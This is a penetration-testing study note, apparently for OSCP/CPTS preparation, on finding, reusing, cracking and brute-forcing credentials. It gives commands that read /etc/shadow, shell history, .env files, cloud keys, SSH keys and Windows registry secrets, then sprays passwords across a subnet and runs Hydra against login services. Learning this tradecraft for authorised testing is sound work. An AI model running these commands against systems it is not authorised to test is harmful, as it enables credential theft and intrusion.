# 07 — Credentials

Credentials are the thread that ties a whole engagement together: a password found on one box unlocks the next box, the database, or root. This note covers the full loop:

1. **Hunt** — where credentials hide on a compromised host
2. **Reuse** — try what you find everywhere
3. **Identify** — work out what kind of hash you have
4. **Crack** — hashcat / John
5. **Brute force** — online guessing with Hydra

Related: [[ssh]] (using found keys) · [[0.7 cred_harvesting]] (Windows/AD stores: LSASS, SAM, NTDS, DPAPI) · [[hashcat]] · [[johntheripper]] · [[hydra]]

---

## 1. Hunting for Credentials on a Host

The most common places are **config files**, **logs**, and **history files**. linPEAS/winPEAS search many of these for you — their output often hands you a password directly:

```
[+] Searching passwords in config PHP files
/var/www/html/config.php: $conn = new mysqli(localhost, 'db_user', 'password123');
```

That one line gives you a database login **and** a password to try against every system user.

### Linux

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# History files — passwords typed as command arguments
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
cat ~/.zsh_history ~/.mysql_history ~/.python_history 2>/dev/null

# Environment — tokens and DB creds
env | grep -iE "pass|key|secret|token|api"

# Web app configs — extremely high value
cat /var/www/html/config.php /var/www/html/wp-config.php /var/www/html/.env 2>/dev/null
grep -rliE "password|passwd|db_pass" /var/www /opt /etc 2>/dev/null

# General configs / backups
find / \( -name "*.conf" -o -name "*.config" -o -name ".env" -o -name "*.bak" \) 2>/dev/null \
  | xargs grep -ilE "password|passwd|secret" 2>/dev/null

# Logs (readable if you're in the adm group)
grep -riE "pass|pwd" /var/log 2>/dev/null | head -50

# SSH keys — and where this host connects / who it trusts
find / \( -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" \) 2>/dev/null
ls -la /home/*/.ssh/ /root/.ssh/ 2>/dev/null
cat ~/.ssh/known_hosts ~/.ssh/config 2>/dev/null

# Stored creds people forget
cat ~/.netrc ~/.git-credentials 2>/dev/null
find / -name ".git" -type d 2>/dev/null      # then: git log -p | grep -iE 'pass|secret|key'

# Vaults → crack offline (section 4)
find / \( -name "*.kdbx" -o -name "*.psafe3" \) 2>/dev/null

# Mail spools
cat /var/mail/* /var/spool/mail/* 2>/dev/null

# Cloud creds
cat ~/.aws/credentials 2>/dev/null; ls -la ~/.azure ~/.config/gcloud 2>/dev/null

# Databases — users/notes tables often hold the next credential
mysql -u <user> -p'<pass>' -e "show databases;"
mysql -u <user> -p'<pass>' <db> -e "select * from users;"
find / \( -name "*.db" -o -name "*.sqlite" \) 2>/dev/null   # sqlite3 file.db ".tables"

# Password hashes (root-only normally)
cat /etc/shadow 2>/dev/null
```

### Windows

The full Windows list (unattend files, registry, PSReadLine, web.config, PuTTY, AutoLogon, SAM backups) lives in [[windows]] → _Filesystem & Credentials_. The top five:

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul
cmdkey /list
type C:\Windows\Panther\Unattend.xml 2>nul
reg query HKLM /f password /t REG_SZ /s 2>nul
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul
```

Memory and system stores (LSASS, SAM, LSA secrets, DPAPI, NTDS) → [[0.7 cred_harvesting]].

---

## 2. Password Reuse — Try It Everywhere

People reuse passwords constantly — the DB password is frequently also a system user's, or root's.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
su -                          # root (needs a TTY — stabilise first)
su <user>                     # each real user from /etc/passwd
sudo -l                       # as the sudo password

# ── ATTACKER MACHINE ──────────────────────────────────────────
ssh <user>@TARGET_IP
nxc smb <subnet>/24 -u <user> -p '<pass>'           # Windows / domain — where else does it work?
nxc winrm <target> -u <user> -p '<pass>'
```

> **App-admin ≠ system-root.** A database or web-app account called `admin` means nothing at OS level — but its _password_ might.

---

## 3. Identifying the Hash

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hashcat --identify hash.txt         # suggests mode numbers
nth --text '<hash>'                 # name-that-hash — alternative identifier
```

### `/etc/shadow` prefixes

|Prefix|Algorithm|hashcat `-m`|John `--format`|
|---|---|---|---|
|`$1$`|md5crypt|500|`md5crypt`|
|`$2a$` / `$2b$` / `$2y$`|bcrypt|3200|`bcrypt`|
|`$5$`|sha256crypt|7400|`sha256crypt`|
|`$6$`|sha512crypt|1800|`sha512crypt`|
|`$y$`|yescrypt|❌ not supported|`crypt` (uses the system's libcrypt)|

> **Modern Debian/Ubuntu/Kali use yescrypt (`$y$`).** hashcat can't crack it — use `john --format=crypt`.

### Windows / AD hashes — the three "hash" types (don't mix them up)

|Type|Where it comes from|Crack|Pass-the-hash?|
|---|---|---|---|
|**NT hash**|SAM, LSASS, NTDS (stored)|`-m 1000`|✅ yes|
|**NetNTLMv2**|Captured on the network (Responder, coercion)|`-m 5600`|❌ crack only|
|**DCC2 / MSCacheV2**|Cached domain logons (`$DCC2$`)|`-m 2100`|❌ crack only|

Kerberos: Kerberoast `-m 13100` · AS-REP roast `-m 18200`.

### Salted vs unsalted

- **Salted** (shadow, bcrypt, DCC2) — each hash must be cracked individually; lookup tables don't help.
- **Unsalted** (raw MD5/SHA1/SHA256, NT) — try online lookup first.

|Site|Notes|
|---|---|
|[crackstation.net](https://crackstation.net/)|MD5, SHA-1, SHA-256, NTLM, LM|
|[hashes.com](https://hashes.com/)|Large database, many algorithms|

> **Never paste client hashes into public sites on a real engagement** — that's leaking client data. Fine for labs.

---

## 4. Cracking

### Hashcat

GPU-accelerated — the fast option for most raw hashes. Full mode table → [[hashcat]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hashcat -m <mode> -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# with rules (capitalise, append digits, leetspeak…)
hashcat -m 1800 -a 0 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# show what's already cracked
hashcat -m 1800 hash.txt --show
```

### John the Ripper

Better for formats that need preprocessing (shadow files, archives, SSH keys, KeePass) and for yescrypt. Full reference → [[johntheripper]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --format=raw-md5 --wordlist=rockyou.txt hash.txt
john --single --format=raw-md5 hash.txt        # mutates usernames — needs "user:hash" lines
john --show hash.txt
```

#### /etc/shadow

John needs `/etc/passwd` and `/etc/shadow` merged:

```bash
# ── ATTACKER MACHINE — after copying both files back ──────────
unshadow passwd shadow > combined.txt
john --wordlist=/usr/share/wordlists/rockyou.txt combined.txt
#   yescrypt ($y$)?  add --format=crypt
```

#### Archives, keys and vaults — the `*2john` helpers

Each helper converts a file into a crackable hash line:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
zip2john archive.zip     > zip.hash
rar2john archive.rar     > rar.hash
ssh2john id_rsa          > ssh.hash         # passphrase-protected SSH key
keepass2john vault.kdbx  > kp.hash
john --wordlist=rockyou.txt <file>.hash
```

> **Is my SSH key encrypted?** Old PEM keys show `Proc-Type: 4,ENCRYPTED`. New `BEGIN OPENSSH PRIVATE KEY` keys look the same either way — just try `ssh -i`; if it asks for a passphrase, it's encrypted → `ssh2john`. Using keys → [[ssh]].

---

## 5. Online Brute Force — Hydra

Guessing passwords against a live service. **Slow, noisy, and can lock accounts** — check the lockout policy first on Windows/AD ([[0.2 breaching]]), and prefer spraying a few likely passwords over a full wordlist. Full syntax → [[hydra]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hydra -l <user> -P rockyou.txt ssh://<target> -t 4      # -t 4: SSH dislikes many parallel tasks
hydra -l <user> -P rockyou.txt ftp://<target>
hydra -L users.txt -P passwords.txt ssh://<target>

# HTTP POST login form — F= is the text shown on a FAILED login
hydra -l admin -P rockyou.txt <target> \
  http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials"
```

---

## Exam Tips (CPTS / OSCP)

- **Read configs before cracking anything** — a plaintext DB password is faster than any wordlist.
- **Every password gets tried everywhere** — `su`, SSH, `sudo -l`, SMB/WinRM across the subnet.
- **Know your three Windows hash types** — only NT hashes can be passed.
- **yescrypt (`$y$`) → John `--format=crypt`**, not hashcat.
- **Keep a running creds table** (user · secret · type · where found · where it works). It drives lateral movement and becomes a report appendix.
- **Hydra last, and gently** — lockouts can end your access (and on a real test, annoy the client).